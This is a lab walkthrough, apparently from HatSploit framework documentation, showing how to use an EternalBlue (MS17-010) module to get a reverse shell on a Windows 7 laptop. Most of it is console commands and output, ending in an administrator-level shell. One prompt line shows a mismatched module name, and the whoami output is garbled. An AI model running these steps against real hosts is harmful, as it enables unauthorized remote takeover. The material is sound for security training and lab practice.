Windows 7 - 10 has a security bug in SMB protocol realisation. This bug allows attacker to exploit RCE (Remote Code Execution) vulnerability and get, for example reverse shell.

This vulnerability called Eternalblue or MS17-010.

## Practising

HatSploit has modules for exploiting MS17-010 in Windows 7, Windows Server 2008, Windows 8 and Windows 10 (PRO). For Windows 7 we have `exploit/windows/smb/win7_ms17_010_eternalblue` for all other platforms - `exploit/windows/smb/ms17_010_eternalblue`.

We will test `exploit/windows/smb/win7_ms17_010_eternalblue` on my Windows 7 Home laptop.

```
(hsf)> set ruse exploit/windows/smb/win7_ms17_010_eternalblue
[*] Using default payload windows/x64/shell_reverse_tcp...
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)> show options
 
Module Options (exploit/windows/smb/win7_ms17_010_eternalblue):
 
    Option     Value                            Required    Description                 
    ------     -----                            --------    -----------                 
    LHOST      0.0.0.0                          yes         Local host to listen on.    
    LPORT      8888                             yes         Local port to listen on.    
    PAYLOAD    windows/x64/shell_reverse_tcp    yes         Payload to use.             
    RHOST                                       yes         Remote host.                
    RPORT      445                              yes         Remote host.                
 
 
Payload Options (windows/x64/shell_reverse_tcp):
 
    Option    Value            Required    Description           
    ------    -----            --------    -----------           
    CBHOST    192.168.2.110    yes         Connect-back host.    
    CBPORT    8888             yes         Connect-back port.    
 
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)>
```

First of all we need to select our target, for me it is `192.168.2.114` with SMB on port `445`.

After this we will need to select payload that will be executed on target, module has `windows/x64/shell_reverse_tcp` payload pre-configured, so I'll use this one.

Next, type `run` to execute attack.

```
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)> set rhost 192.168.2.114
[i] RHOST ==> 192.168.2.114
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)> run
[*] Sending payload stage...
[*] Executing payload...
[*] Listening on port 8888...
[i] Target OS: Windows 7 Home Basic 7601 Service Pack 1
[+] SMB1 session setup allocate nonpaged pool success!
[+] SMB1 session setup allocate nonpaged pool success!
[+] Recieved INVALID_PARAMETER response status!
[*] Establishing connection...
[+] Session 0 opened!
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)>
```

Great! We got a session, that means that exploit completed successfully.

Let's check that this works correctly. I'll spawn an interactive connection with the session we obtained after the payload executed.

```
(hsf: exploit: Windows 7 SMB MS17-010 Eternalblue RCE)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Type     Host             Port    Latitude      Longitude    
    --    --------    ----     ----             ----    --------      ---------    
    0     windows     shell    192.168.2.114    8888    [redacted]    [redacted]     
 
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)> sessions -i 0
[*] Interacting with session 0...
[+] Interactive connection spawned!
[i] Type commands below.

Microsoft Windows [Version 6.1.7601]
(c) Microsoft Corporation (Microsoft Corp.), 2009. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\⥬

C:\Windows\system32>
```

Also `nt authority\⥬` means that we are an Administrator.